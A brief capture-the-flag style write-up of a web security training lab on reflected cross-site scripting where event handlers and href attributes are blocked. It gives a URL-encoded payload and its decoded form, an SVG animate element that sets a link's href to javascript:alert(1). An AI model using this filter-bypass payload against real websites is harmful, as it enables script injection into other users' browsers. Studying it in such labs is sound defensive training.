## Lab: Reflected XSS with event handlers and href attributes blocked

`href` attributes are blocked. Then try to achieve same functionality as `<a href="">Click me</a>`

### Payload
```
https://0a7c00600327e21d809903a0007200b1.web-security-academy.net/?search=%3Csvg%3E%3Ca%3E%3Canimate+attributeName%3Dhref+values%3Djavascript%3Aalert(1)+%2F%3E%3Ctext+x%3D20+y%3D20%3EClick%20me%3C%2Ftext%3E%3C%2Fa%3E
```
Where `search`:
```
%3Csvg%3E%3Ca%3E%3Canimate+attributeName%3Dhref+values%3Djavascript%3Aalert(1)+%2F%3E%3Ctext+x%3D20+y%3D20%3EClick%20me%3C%2Ftext%3E%3C%2Fa%3E
```
Maps to:
```HTML
<svg>
    <a>
        <animate attributeName=href values=javascript:alert(1) />
        <text x=20 y=20>Click me</text>
    </a>
```
![alt text](image.png)
![alt text](image-1.png)